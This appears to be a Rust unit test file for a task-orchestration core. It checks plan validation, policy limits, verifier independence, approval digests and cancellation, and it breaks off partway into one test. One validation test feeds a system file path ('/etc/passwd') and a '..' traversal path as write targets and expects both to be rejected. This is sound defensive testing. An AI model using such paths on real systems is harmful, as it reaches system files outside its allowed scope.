//! Deterministic unit and breakpoint tests for the M4 unified authoritative core (ADR-002).

use std::collections::{BTreeMap, BTreeSet};
use wovra_core::{
    Now,
    home::{
        Access, Action, Candidate, CanonicalEffectRequest, CloseReason, CorePolicy, Decision, Device,
        EffectKind, EffectSubject, GraphWait, HomeState, HostBinding, Identity, Input, InputDeliveryState,
        InputRef, InputResolution, IsolationProof, JobKind, JobMessage, JobResult, JobState, LeadBounds,
        LeadTurn, Limits, PolicyLayer, ProbeOutcome, RemoteOutcome, RepoRoot, ResolveRestored,
        ResolveUncertainInput, RestoreFacts, RestoreItemKind, RestorePhase, RestoreResolution, Role,
        TaskSpec, UnifiedAction, Usage, VerifyTemplate, WaitReason, Workspace, binding_digest, plan_digest,
        validate_plan,
    },
};
use wovra_protocol::{
    MAX_LEAD_OUTCOME_BYTES, freeze_command, freeze_lead_outcome, sha256,
    v1::{
        self, ApprovalState, EffectKindV2, EffectState, ErrorCode, GraphNodeStatusProto, GraphStatusProto,
        HomeMode, ProcessEvidence, ResultKind, TaskKind, TaskState, Verdict, VerificationTrust,
        command::Kind, envelope::Body, event, lead_outcome, write_policy,
    },
};

const WS: &str = "w1";
const SESSION: &str = "s1";

struct Harness {
    state: HomeState,
    now: Now,
    cmd_seq: u64,
}

impl Harness {
    fn new(devices: Vec<Device>) -> Self {
        let mut state = HomeState { unified_enabled: true, ..HomeState::default() };
        let now = Now { mono_ms: 10_000, wall_ms: 1_790_000_000_000 };
        let workspace = Workspace {
            id: WS.into(),
            home_id: "home-1".into(),
            epoch: (1 << 32) | 1,
            mode: HomeMode::Active,
            policy_generation: 1,
            budget_total: 10_000,
            budget_reserved: 0,
            budget_spent: 0,
            next_queue_no: 1,
            next_approval_no: 1,
            limits: Limits::default(),
        };
        let d = state.decide(&Input::Init { workspace: Box::new(workspace), devices }, now);
        apply(&mut state, &d);
        Self { state, now, cmd_seq: 0 }
    }

    fn apply_input(&mut self, input: Input) -> Decision {
        let d = self.state.decide(&input, self.now);
        apply(&mut self.state, &d);
        assert!(self.state.unified.budget.conserved(), "budget conservation violated");
        d
    }

    fn next_cmd(&mut self, prefix: &str) -> String {
        self.cmd_seq += 1;
        format!("{prefix}{}", self.cmd_seq)
    }

    fn id(device: &str) -> Identity {
        Identity { workspace: WS.into(), device: device.into() }
    }

    fn cmd(&mut self, device: &str, kind: Kind) -> Decision {
        let cmd_id = self.next_cmd("c");
        let frame = freeze_command(&cmd_id, kind).expect("valid command");
        self.apply_input(Input::Message { from: Self::id(device), body: Body::Command(frame) })
    }

    fn msg(&mut self, device: &str, body: Body) -> Decision {
        self.apply_input(Input::Message { from: Self::id(device), body })
    }

    fn heartbeat(&mut self, device: &str, caps: &[&str], slots: u32) -> Decision {
        self.msg(
            device,
            Body::Heartbeat(v1::Heartbeat {
                capabilities: caps.iter().map(|s| (*s).to_owned()).collect(),
                slots,
            }),
        )
    }

    fn configure_policy_and_repo(&mut self, policy: CorePolicy, publisher: &str) {
        let d = self.apply_input(Input::SetPolicy(Box::new(policy)));
        assert!(d.refused.is_none(), "{d:?}");
        let d = self.apply_input(Input::SetRepoRoot(RepoRoot {
            repo_id: "repo-1".into(),
            publisher_device: publisher.into(),
            base: "base-sha-0".into(),
            target_branch: "main".into(),
            expected_target_sha: "base-sha-0".into(),
        }));
        assert!(d.refused.is_none(), "{d:?}");
    }

    fn bind_host(&mut self, device: &str, host_id: &str, is_mac: bool, can_verify: bool) {
        let d = self.apply_input(Input::BindHost(HostBinding {
            device: device.into(),
            host_id: host_id.into(),
            binding_gen: 1,
            is_mac,
            can_verify,
            history_access: true,
        }));
        assert!(d.refused.is_none(), "{d:?}");
    }

    /// Claims and starts the active attempt of `task`, returning its `LeaseRef`.
    fn start_active_attempt(&mut self, task: &str) -> v1::LeaseRef {
        let a_id = self.state.tasks[task].active_attempt.clone().expect("active attempt");
        let a = self.state.attempts[&a_id].clone();
        let lref =
            v1::LeaseRef { task: a.task.clone(), attempt: a.id.clone(), epoch: a.epoch, fence: a.fence };
        let d1 = self.msg(&a.runner, Body::Claimed(v1::Claimed { r#ref: Some(lref.clone()), echo: 1 }));
        assert!(error_of(&d1).is_none(), "{d1:?}");
        let d2 = self.msg(&a.runner, Body::Started(v1::Started { r#ref: Some(lref.clone()), echo: 2 }));
        assert!(error_of(&d2).is_none(), "{d2:?}");
        assert_eq!(self.state.tasks[task].state, TaskState::Running);
        lref
    }

    fn report_stopped(&mut self, lref: &v1::LeaseRef) -> Decision {
        let runner = self.state.attempts[&lref.attempt].runner.clone();
        self.msg(
            &runner,
            Body::AttemptReport(v1::AttemptReport {
                r#ref: Some(lref.clone()),
                evidence: ProcessEvidence::Stopped as i32,
            }),
        )
    }

    fn complete_and_stop(&mut self, lref: &v1::LeaseRef, manifest: &str, cost: u64) -> Decision {
        if let Some(x) = self.state.unified.tasks.get(&lref.task)
            && x.bound_attempt != lref.attempt
        {
            let d_bind = self.apply_input(Input::BindTaskManifest {
                task: lref.task.clone(),
                attempt: lref.attempt.clone(),
                manifest: manifest.into(),
                expected_result_commit: format!("commit-{manifest}"),
            });
            assert!(d_bind.refused.is_none(), "{d_bind:?}");
        }
        let runner = self.state.attempts[&lref.attempt].runner.clone();
        let d = self.msg(
            &runner,
            Body::Complete(v1::Complete {
                r#ref: Some(lref.clone()),
                last_chunk: 0,
                manifest: manifest.into(),
                cost_units: cost,
            }),
        );
        assert!(error_of(&d).is_none(), "{d:?}");
        self.report_stopped(lref)
    }

    fn pass_job(&mut self, assignment_id: &str, candidate: Option<Candidate>) -> Decision {
        let j = self.state.unified.jobs[assignment_id].clone();
        let from = Self::id(&j.verifier_device);
        let d = self.apply_input(Input::Job {
            from: from.clone(),
            assignment_id: assignment_id.into(),
            job_gen: j.job_gen,
            message: JobMessage::Claim,
        });
        assert!(d.refused.is_none(), "{d:?}");
        let result_commit = match j.kind {
            JobKind::NodeVerify => j.expected_result_commit.clone(),
            _ => candidate
                .as_ref()
                .map(|c| c.candidate_sha.clone())
                .or_else(|| j.candidate.as_ref().map(|c| c.candidate_sha.clone()))
                .unwrap_or_else(|| format!("commit-{assignment_id}")),
        };
        let d = self.apply_input(Input::Job {
            from,
            assignment_id: assignment_id.into(),
            job_gen: j.job_gen,
            message: JobMessage::Report {
                result: Box::new(JobResult {
                    passed: true,
                    exit_code: 0,
                    result_digest: sha256(assignment_id.as_bytes()),
                    log_object_sha256: sha256(format!("log-{assignment_id}").as_bytes()),
                    result_commit,
                    composed_bundle_sha256: if j.kind == JobKind::ComposeBaseline {
                        sha256(b"composed")
                    } else {
                        [0; 32]
                    },
                    candidate,
                    cost_units: j.budget_units,
                }),
                evidence: ProcessEvidence::Stopped,
            },
        });
        assert!(d.refused.is_none(), "{d:?}");
        d
    }

    fn advance_ms(&mut self, ms: u64) {
        self.now.mono_ms += ms;
        self.now.wall_ms += ms;
    }
}

fn apply(state: &mut HomeState, d: &Decision) {
    d.changes.iter().for_each(|c| state.apply(c));
    d.unified.iter().for_each(|c| state.unified.apply(c));
}

fn dev(id: &str, roles: &[Role]) -> Device {
    Device {
        id: id.into(),
        user: "u1".into(),
        roles: roles.iter().copied().collect(),
        access: Access::All,
        revoked: false,
    }
}

fn all_roles() -> Vec<Role> {
    vec![Role::Read, Role::Submit, Role::Execute, Role::Approve, Role::Manage]
}

fn error_of(d: &Decision) -> Option<ErrorCode> {
    d.send.iter().find_map(|(_, b)| match b {
        Body::Error(e) => ErrorCode::try_from(e.code).ok(),
        _ => None,
    })
}

fn default_policy(devices: &[&str]) -> CorePolicy {
    CorePolicy {
        workspace: PolicyLayer {
            write_roots: Some(BTreeSet::from(["src".into()])),
            read_roots: None,
            needs: None,
            models: Some(BTreeSet::from(["m1".into()])),
            max_budget_units: Some(500),
        },
        persona: PolicyLayer::default(),
        devices: devices.iter().map(|d| ((*d).to_owned(), PolicyLayer::default())).collect(),
        engines: BTreeMap::from([("codex".into(), PolicyLayer::default())]),
        max_depth: Some(4),
        max_concurrency: Some(4),
        auto_approve_units: 100,
        restricted_paths: BTreeSet::from(["src/secret".into()]),
        require_plan_approval: false,
        allow_single_host_self_verify: false,
        mac_only_verify: BTreeSet::from(["xcodebuild test".into()]),
        verify_templates: BTreeMap::from([
            (
                "cargo-test".into(),
                VerifyTemplate {
                    id: "cargo-test".into(),
                    command: "cargo test".into(),
                    required_needs: BTreeSet::new(),
                    requires_history_access: false,
                    mac_only: false,
                },
            ),
            (
                "xcode-test".into(),
                VerifyTemplate {
                    id: "xcode-test".into(),
                    command: "xcodebuild test".into(),
                    required_needs: BTreeSet::from(["xcode".into()]),
                    requires_history_access: false,
                    mac_only: true,
                },
            ),
        ]),
        verify_job_budget_units: 0,
        lead_bounds: LeadBounds::default(),
        pricing_version: "p-v1".into(),
    }
}

fn node_spec(
    id: &str,
    deps: &[&str],
    write_paths: &[&str],
    verify_cmd: &str,
    budget: u64,
    needs: &[&str],
) -> v1::GraphNodeSpec {
    v1::GraphNodeSpec {
        node_id: id.into(),
        title: format!("Node {id}"),
        goal: format!("Edit {id}"),
        non_goals: vec![],
        deps: deps.iter().map(|s| (*s).to_owned()).collect(),
        task_kind: TaskKind::CodeEdit as i32,
        write_policy: Some(v1::WritePolicy {
            policy: Some(write_policy::Policy::WriteSubset(v1::WriteSubset {
                allowed_paths: write_paths.iter().map(|s| (*s).to_owned()).collect(),
                allowed_read_paths: vec![],
            })),
        }),
        result_kind: ResultKind::GitArtifact as i32,
        verify_cmd: verify_cmd.into(),
        budget_units: budget,
        engine: "codex".into(),
        model: "m1".into(),
        needs: needs.iter().map(|s| (*s).to_owned()).collect(),
    }
}

fn plan(nodes: Vec<v1::GraphNodeSpec>, budget: u64, combo: &str) -> v1::GraphPlan {
    v1::GraphPlan {
        title: "Plan".into(),
        goal: "Goal".into(),
        base: "base-sha-0".into(),
        target_branch: "main".into(),
        budget_units: budget,
        max_depth: 0,
        max_concurrency: 0,
        combo_test_cmd: combo.into(),
        nodes,
    }
}

fn standalone_spec(task: &str, path: &str, budget: u64, retry_safe: bool) -> TaskSpec {
    TaskSpec {
        task: task.into(),
        session: SESSION.into(),
        text: String::new(),
        input: "do work".into(),
        base: "base-sha-0".into(),
        needs: vec![],
        write_paths: vec![path.into()],
        read_paths: vec![],
        verify_cmd: "cargo test".into(),
        engine: "codex".into(),
        model: "m1".into(),
        budget_units: budget,
        retry_safe,
    }
}

// ============================================================================
// 1. Unified Graph Validation, Admission, Policy Intersection & LeadOutcome
// ============================================================================

#[test]
fn validate_plan_enforces_size_ids_cycles_depth_concurrency_paths_and_budget() {
    // Empty nodes rejected
    let empty = plan(vec![], 10, "cargo test");
    assert!(validate_plan(&empty, Some(4)).is_err());

    // >32 nodes rejected
    let too_many = (0..33)
        .map(|i| node_spec(&format!("n{i}"), &[], &[&format!("src/f{i}.rs")], "cargo test", 1, &[]))
        .collect();
    assert!(validate_plan(&plan(too_many, 40, "cargo test"), Some(4)).is_err());

    // Duplicate IDs (case-insensitive) rejected
    let dup = plan(
        vec![
            node_spec("Alpha", &[], &["src/a.rs"], "cargo test", 5, &[]),
            node_spec("alpha", &[], &["src/b.rs"], "cargo test", 5, &[]),
        ],
        10,
        "cargo test",
    );
    assert!(validate_plan(&dup, Some(4)).is_err());

    // Cycle rejected
    let cyc = plan(
        vec![
            node_spec("a", &["b"], &["src/a.rs"], "cargo test", 5, &[]),
            node_spec("b", &["a"], &["src/b.rs"], "cargo test", 5, &[]),
        ],
        10,
        "cargo test",
    );
    assert!(validate_plan(&cyc, Some(4)).is_err());

    // Depth cap: default cfg_depth = 2 rejects depth 3; explicit cfg_depth = 10 clamps to 8
    let chain3 = plan(
        vec![
            node_spec("a", &[], &["src/a.rs"], "cargo test", 5, &[]),
            node_spec("b", &["a"], &["src/b.rs"], "cargo test", 5, &[]),
            node_spec("c", &["b"], &["src/c.rs"], "cargo test", 5, &[]),
        ],
        15,
        "cargo test",
    );
    assert!(validate_plan(&chain3, None).is_err());
    assert!(validate_plan(&chain3, Some(3)).is_ok());

    let mut chain9_nodes = vec![node_spec("n1", &[], &["src/1.rs"], "cargo test", 1, &[])];
    for i in 2..=9 {
        let prev = format!("n{}", i - 1);
        chain9_nodes.push(node_spec(
            &format!("n{i}"),
            &[prev.as_str()],
            &[&format!("src/{i}.rs")],
            "cargo test",
            1,
            &[],
        ));
    }
    assert!(validate_plan(&plan(chain9_nodes, 9, "cargo test"), Some(12)).is_err());

    // Empty WriteSubset, absolute path, and `..` traversal rejected
    let empty_ws = plan(vec![node_spec("a", &[], &[], "cargo test", 5, &[])], 5, "cargo test");
    assert!(validate_plan(&empty_ws, Some(2)).is_err());
    let abs_path = plan(vec![node_spec("a", &[], &["/etc/passwd"], "cargo test", 5, &[])], 5, "cargo test");
    assert!(validate_plan(&abs_path, Some(2)).is_err());
    let dotdot =
        plan(vec![node_spec("a", &[], &["src/../secret.rs"], "cargo test", 5, &[])], 5, "cargo test");
    assert!(validate_plan(&dotdot, Some(2)).is_err());

    // Concurrency > 8 rejected
    let mut bad_conc = plan(vec![node_spec("a", &[], &["src/a.rs"], "cargo test", 5, &[])], 5, "cargo test");
    bad_conc.max_concurrency = 9;
    assert!(validate_plan(&bad_conc, Some(2)).is_err());

    // Budget sum exceeding plan budget rejected
    let over_budget = plan(
        vec![
            node_spec("a", &[], &["src/a.rs"], "cargo test", 8, &[]),
            node_spec("b", &[], &["src/b.rs"], "cargo test", 8, &[]),
        ],
        10,
        "cargo test",
    );
    assert!(validate_plan(&over_budget, Some(2)).is_err());
}

#[test]
fn graph_admission_policy_intersection_verifier_precheck_and_plan_approval() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    let mut pol = default_policy(&["r1", "r2"]);
    pol.persona.models = Some(BTreeSet::from(["m1".into()]));
    h.configure_policy_and_repo(pol, "r2");

    // Two devices bound to the SAME physical host_id MUST NOT count as independent!
    h.bind_host("r1", "host-shared", false, true);
    h.bind_host("r2", "host-shared", false, true);
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);

    // 1. Policy intersection: plan cannot escalate outside workspace write_roots ("src")
    let escalated = plan(vec![node_spec("a", &[], &["Cargo.toml"], "cargo test", 10, &[])], 10, "cargo test");
    let d = h.cmd(
        "op",
        Kind::CreateGraph(v1::CreateGraph {
            graph_id: "g-esc".into(),
            session: SESSION.into(),
            plan: Some(escalated),
        }),
    );
    assert_eq!(error_of(&d), Some(ErrorCode::PermissionDenied));
    assert!(!h.state.unified.graphs.contains_key("g-esc"));

    // 2. Whole-graph verifier precheck pauses with NoIndependentVerifierAvailable when only 1 physical host exists
    let p_ok =
        plan(vec![node_spec("a", &[], &["src/secret/key.rs"], "cargo test", 20, &[])], 20, "cargo test");
    let d = h.cmd(
        "op",
        Kind::CreateGraph(v1::CreateGraph {
            graph_id: "g1".into(),
            session: SESSION.into(),
            plan: Some(p_ok.clone()),
        }),
    );
    assert!(error_of(&d).is_none(), "{d:?}");
    let g = &h.state.unified.graphs["g1"];
    assert_eq!(g.status, GraphStatusProto::Paused);
    assert_eq!(g.wait, Some(GraphWait::NoIndependentVerifierAvailable));

    // 3. Rebind r2 to a distinct physical host -> graph advances to AwaitingPlanApproval (restricted path)
    let d = h.apply_input(Input::BindHost(HostBinding {
        device: "r2".into(),
        host_id: "host-2".into(),
        binding_gen: 2,
        is_mac: false,
        can_verify: true,
        history_access: true,
    }));
    assert!(d.refused.is_none());
    let g = &h.state.unified.graphs["g1"];
    assert_eq!(g.status, GraphStatusProto::AwaitingPlanApproval);
    let ap = g.approval.clone().expect("plan approval");
    assert_eq!(ap.plan_digest, plan_digest(&p_ok));
    assert_eq!(ap.graph_version, 1);

    // Wrong digest rejected
    let bad = h.cmd(
        "op",
        Kind::DecideGraphPlan(v1::DecideGraphPlan {
            graph_id: "g1".into(),
            graph_version: 1,
            plan_digest: vec![9; 32],
            policy_generation: ap.policy_generation,
            expires_at_ms: ap.expires_at_ms,
            verdict: Verdict::Approve as i32,
        }),
    );
    assert_eq!(error_of(&bad), Some(ErrorCode::VersionConflict));

    // Exact match approves -> Running; second decision is single-winner rejected
    let ok = h.cmd(
        "op",
        Kind::DecideGraphPlan(v1::DecideGraphPlan {
            graph_id: "g1".into(),
            graph_version: 1,
            plan_digest: ap.plan_digest.to_vec(),
            policy_generation: ap.policy_generation,
            expires_at_ms: ap.expires_at_ms,
            verdict: Verdict::Approve as i32,
        }),
    );
    assert!(error_of(&ok).is_none(), "{ok:?}");
    assert_eq!(h.state.unified.graphs["g1"].status, GraphStatusProto::Running);

    let second = h.cmd(
        "op",
        Kind::DecideGraphPlan(v1::DecideGraphPlan {
            graph_id: "g1".into(),
            graph_version: 1,
            plan_digest: ap.plan_digest.to_vec(),
            policy_generation: ap.policy_generation,
            expires_at_ms: ap.expires_at_ms,
            verdict: Verdict::Deny as i32,
        }),
    );
    assert_eq!(error_of(&second), Some(ErrorCode::VersionConflict));

    // Node task_id is an independent short id (not "g1/a" or "g1:a")
    let node = h.state.unified.nodes_of("g1", 1)["a"].clone();
    let tid = node.task.expect("task created");
    assert!(!tid.contains("g1") && tid.starts_with("t-") && tid.len() <= 64);
}

#[test]
fn lead_outcome_exact_binding_size_cap_and_separate_storage_from_receipt() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    h.configure_policy_and_repo(default_policy(&["r1", "r2"]), "r2");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);

    let d = h.apply_input(Input::StartLeadTurn {
        from: Harness::id("op"),
        command_id: "lead-cmd-1".into(),
        turn: Box::new(LeadTurn {
            task: "t-lead".into(),
            turn_id: "turn-1".into(),
            session: SESSION.into(),
            buddy_id: "buddy-1".into(),
            replan: false,
            input: "plan this".into(),
            base: "base-sha-0".into(),
            needs: vec![],
            read_paths: vec![],
            engine: "codex".into(),
            model: "m1".into(),
            command_units: 100,
            turn_units: 10,
        }),
    });
    assert!(d.refused.is_none(), "{d:?}");

    // Buddy serialization: second command for same buddy while first is active is rejected
    let busy = h.apply_input(Input::StartLeadTurn {
        from: Harness::id("op"),
        command_id: "lead-cmd-2".into(),
        turn: Box::new(LeadTurn {
            task: "t-lead-2".into(),
            turn_id: "turn-2".into(),
            session: SESSION.into(),
            buddy_id: "buddy-1".into(),
            replan: false,
            input: "other".into(),
            base: "base-sha-0".into(),
            needs: vec![],
            read_paths: vec![],
            engine: "codex".into(),
            model: "m1".into(),
            command_units: 50,
            turn_units: 10,
        }),
    });
    assert_eq!(busy.refused.as_ref().map(|r| r.code), Some(ErrorCode::VersionConflict));

    let lref = h.start_active_attempt("t-lead");
    let runner = h.state.attempts[&lref.attempt].runner.clone();
    let rev = h.state.tasks["t-lead"].rev;

    // Oversized payload (> 256 KiB) rejected
    let d_big = h.msg(
        &runner,
        Body::LeadOutcomeReport(v1::LeadOutcomeReport {
            binding: Some(v1::LeadOutcomeBinding {
                r#ref: Some(lref.clone()),
                turn_id: "turn-1".into(),
                task_rev: rev,
            }),
            payload: vec![0u8; MAX_LEAD_OUTCOME_BYTES + 1],
        }),
    );
    assert_eq!(error_of(&d_big), Some(ErrorCode::InvalidMessage));

    // Wrong task_rev rejected
    let reply = v1::LeadOutcome {
        outcome: Some(lead_outcome::Outcome::DirectReply(v1::DirectReply { text: "done".into() })),
    };
    let payload = freeze_lead_outcome(&reply).unwrap();
    let d_rev = h.msg(
        &runner,
        Body::LeadOutcomeReport(v1::LeadOutcomeReport {
            binding: Some(v1::LeadOutcomeBinding {
                r#ref: Some(lref.clone()),
                turn_id: "turn-1".into(),
                task_rev: rev + 1,
            }),
            payload: payload.clone(),
        }),
    );
    assert_eq!(error_of(&d_rev), Some(ErrorCode::VersionConflict));

    // Exact binding succeeds and stores LeadOutcome separately from user Receipt
    let d_ok = h.msg(
        &runner,
        Body::LeadOutcomeReport(v1::LeadOutcomeReport {
            binding: Some(v1::LeadOutcomeBinding {
                r#ref: Some(lref.clone()),
                turn_id: "turn-1".into(),
                task_rev: rev,
            }),
            payload: payload.clone(),
        }),
    );
    assert!(error_of(&d_ok).is_none(), "{d_ok:?}");
    assert!(h.state.unified.lead_outcomes.contains_key(&("t-lead".into(), "turn-1".into())));
    assert!(h.state.receipts.contains_key(&("op".into(), "lead-cmd-1".into())));

    // Conflicting second outcome for same turn rejected
    let ask = freeze_lead_outcome(&v1::LeadOutcome {
        outcome: Some(lead_outcome::Outcome::AskUser(v1::AskUser {
            question: "which?".into(),
            options: vec![],
        })),
    })
    .unwrap();
    let d_dup = h.msg(
        &runner,
        Body::LeadOutcomeReport(v1::LeadOutcomeReport {
            binding: Some(v1::LeadOutcomeBinding {
                r#ref: Some(lref.clone()),
                turn_id: "turn-1".into(),
                task_rev: rev,
            }),
            payload: ask,
        }),
    );
    assert_eq!(error_of(&d_dup), Some(ErrorCode::IdReused));
}

#[test]
fn cancel_graph_waits_for_stop_proof_settlement() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    h.configure_policy_and_repo(default_policy(&["r1", "r2"]), "r2");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);

    let p = plan(vec![node_spec("a", &[], &["src/a.rs"], "cargo test", 10, &[])], 10, "cargo test");
    h.cmd(
        "op",
        Kind::CreateGraph(v1::CreateGraph {
            graph_id: "g-cancel".into(),
            session: SESSION.into(),
            plan: Some(p),
        }),
    );
    let tid = h.state.unified.nodes_of("g-cancel", 1)["a"].task.clone().unwrap();
    let lref = h.start_active_attempt(&tid);

    let rev = h.state.unified.graphs["g-cancel"].rev;
    let d = h.cmd(
        "op",
        Kind::CancelGraph(v1::CancelGraph {
            graph_id: "g-cancel".into(),
            expected_rev: rev,
            create_command: String::new(),
        }),
    );
    assert!(error_of(&d).is_none());
    assert_eq!(h.state.unified.graphs["g-cancel"].status, GraphStatusProto::CancelRequested);
    assert_eq!(h.state.tasks[&tid].state, TaskState::CancelRequested);
    assert!(d.send.iter().any(|(_, b)| matches!(b, Body::StopOrder(_))));

    // Stop proof settles the task; billing settlement completes the graph cancellation!
    h.report_stopped(&lref);
    assert_eq!(h.state.tasks[&tid].state, TaskState::Cancelled);
    assert_eq!(h.state.unified.graphs["g-cancel"].status, GraphStatusProto::CancelRequested);
    h.apply_input(Input::ResolveCost {
        from: Harness::id("op"),
        command_id: "rc-cancel".into(),
        attempt: lref.attempt.clone(),
        request_id: String::new(),
        units: 2,
    });
    assert_eq!(h.state.unified.graphs["g-cancel"].status, GraphStatusProto::Cancelled);
}

#[test]
fn u4_single_mac_self_verify_propagates_monotonically_across_replan_and_integration() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("mac1", &[Role::Read, Role::Execute]),
        dev("linux1", &[Role::Read, Role::Execute]),
    ]);
    let mut pol = default_policy(&["mac1", "linux1"]);
    pol.allow_single_host_self_verify = true;
    pol.mac_only_verify = BTreeSet::from(["xcodebuild test".into()]);
    h.configure_policy_and_repo(pol.clone(), "mac1");
    h.bind_host("mac1", "host-mac", true, true);
    h.bind_host("linux1", "host-linux", false, true);
    h.heartbeat("mac1", &["xcode"], 2);
    // linux1 does NOT have xcode capability, so mac1 is the only capable Mac online.
    h.heartbeat("linux1", &[], 2);

    // Non-Mac-only verify command MUST NOT abuse U4 exception when only mac1 is online
    let non_mac =
        plan(vec![node_spec("x", &[], &["src/x.rs"], "cargo test", 10, &["xcode"])], 10, "cargo test");
    h.cmd(
        "op",
        Kind::CreateGraph(v1::CreateGraph {
            graph_id: "g-non-u4".into(),
            session: SESSION.into(),
            plan: Some(non_mac),
        }),
    );
    assert_eq!(h.state.unified.graphs["g-non-u4"].status, GraphStatusProto::Paused);
    assert_eq!(h.state.unified.graphs["g-non-u4"].wait, Some(GraphWait::NoIndependentVerifierAvailable));

    // Mac-only verify command with single Mac online succeeds via U4 SelfVerifiedSingleHost
    let p1 = plan(
        vec![
            node_spec("a", &[], &["src/a.rs"], "xcodebuild test", 10, &["xcode"]),
            node_spec("b", &["a"], &["src/b.rs"], "xcodebuild test", 10, &["xcode"]),
        ],
        40,
        "xcodebuild test",
    );
    h.cmd(
        "op",
        Kind::CreateGraph(v1::CreateGraph {
            graph_id: "g-u4".into(),
            session: SESSION.into(),
            plan: Some(p1.clone()),
        }),
    );
    assert_eq!(h.state.unified.graphs["g-u4"].status, GraphStatusProto::Running);
    let tid_a = h.state.unified.nodes_of("g-u4", 1)["a"].task.clone().unwrap();
    let lref_a = h.start_active_attempt(&tid_a);
    h.complete_and_stop(&lref_a, "man-a", 4);
    let job_a = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some(tid_a.as_str()))
        .unwrap()
        .assignment_id
        .clone();
    assert!(h.state.unified.jobs[&job_a].self_verify);
    h.pass_job(&job_a, None);
    assert_eq!(
        h.state.unified.nodes_of("g-u4", 1)["a"].accepted.as_ref().unwrap().trust,
        VerificationTrust::SelfVerifiedSingleHost
    );

    // Now bring a second independent host online with xcode capability and replan to v2!
    let d_add = h.apply_input(Input::AddDevice(dev("mac2", &[Role::Read, Role::Execute])));
    assert!(d_add.refused.is_none());
    let mut pol2 = pol.clone();
    pol2.devices.insert("mac2".into(), PolicyLayer::default());
    h.apply_input(Input::SetPolicy(Box::new(pol2)));
    h.bind_host("mac2", "host-mac-2", true, true);
    h.heartbeat("mac2", &["xcode"], 2);

    // Stop node b before replanning so v2 can proceed cleanly
    let rev = h.state.unified.graphs["g-u4"].rev;
    let d_replan = h.cmd(
        "op",
        Kind::TriggerReplan(v1::TriggerReplan {
            graph_id: "g-u4".into(),
            graph_version: 1,
            expected_rev: rev,
            reason: "replan".into(),
        }),
    );
    assert!(error_of(&d_replan).is_none(), "{d_replan:?}");
    assert_eq!(h.state.unified.graphs["g-u4"].version, 2);

    // Node A was reused in v2 and MUST retain SelfVerifiedSingleHost!
    let node_a_v2 = h.state.unified.nodes_of("g-u4", 2)["a"].clone();
    assert_eq!(node_a_v2.reused_from_task.as_deref(), Some(tid_a.as_str()));
    assert_eq!(node_a_v2.accepted.as_ref().unwrap().trust, VerificationTrust::SelfVerifiedSingleHost);

    // Settle v1 node b attempt so v2 node b's path lock clears
    if let Some(tid_b1) = h.state.unified.nodes_of("g-u4", 1)["b"].task.clone()
        && let Some(a_b1) = h.state.tasks[&tid_b1].active_attempt.clone()
    {
        let a = h.state.attempts[&a_b1].clone();
        h.report_stopped(&v1::LeaseRef { task: a.task, attempt: a.id, epoch: a.epoch, fence: a.fence });
    }

    // Complete and independently verify node b in v2 on mac2!
    let tid_b2 = h.state.unified.nodes_of("g-u4", 2)["b"].task.clone().unwrap();
    let lref_b2 = h.start_active_attempt(&tid_b2);
    h.complete_and_stop(&lref_b2, "man-b2", 4);
    let job_b2 = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some(tid_b2.as_str()))
        .unwrap()
        .assignment_id
        .clone();
    assert!(!h.state.unified.jobs[&job_b2].self_verify, "node b2 verified independently");
    h.pass_job(&job_b2, None);

    // Even though node b2 was independently verified, its upstream ancestor A was self-verified!
    assert_eq!(
        h.state.unified.nodes_of("g-u4", 2)["b"].accepted.as_ref().unwrap().trust,
        VerificationTrust::SelfVerifiedSingleHost
    );
    assert_eq!(h.state.unified.graphs["g-u4"].trust, VerificationTrust::SelfVerifiedSingleHost);

    // Pass BuildCandidate and IntegrateGraph -> Publish approval MUST STILL carry SelfVerifiedSingleHost!
    let build_id = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::BuildCandidate && j.graph == Some(("g-u4".into(), 2)))
        .unwrap()
        .assignment_id
        .clone();
    let cand = Candidate {
        integration_gen: h.state.unified.graphs["g-u4"].integration_gen,
        candidate_kind: "graph_integration".into(),
        candidate_sha: "cand-sha-1".into(),
        bundle_sha256: sha256(b"bundle"),
        diff_object_sha256: sha256(b"diff"),
        diff_complete: true,
        test_digest: sha256(b"test"),
        test_log_object_sha256: sha256(b"test-log"),
        publish_ref: "refs/heads/wovra/g-u4".into(),
    };
    h.pass_job(&build_id, Some(cand));
    let integ_id = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::IntegrateGraph && j.graph == Some(("g-u4".into(), 2)))
        .unwrap()
        .assignment_id
        .clone();
    h.pass_job(&integ_id, None);

    assert_eq!(h.state.unified.graphs["g-u4"].status, GraphStatusProto::AwaitingPublishApproval);
    assert_eq!(h.state.unified.graphs["g-u4"].trust, VerificationTrust::SelfVerifiedSingleHost);
    let pub_eff = h.state.unified.effects.values().find(|e| e.kind == EffectKind::GitPublish).unwrap();
    assert_eq!(pub_eff.trust, VerificationTrust::SelfVerifiedSingleHost);
}

// ============================================================================
// 2. Strict 4-Set Separation, Single-Slot Anti-Oversell, UnprovenStop & Same-Path
// ============================================================================

#[test]
fn single_slot_disjoint_path_anti_oversell_across_cancel_and_unproven_stop() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    h.configure_policy_and_repo(default_policy(&["r1", "r2"]), "r2");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    // Single-slot runner r1 (only r1 online for execution)
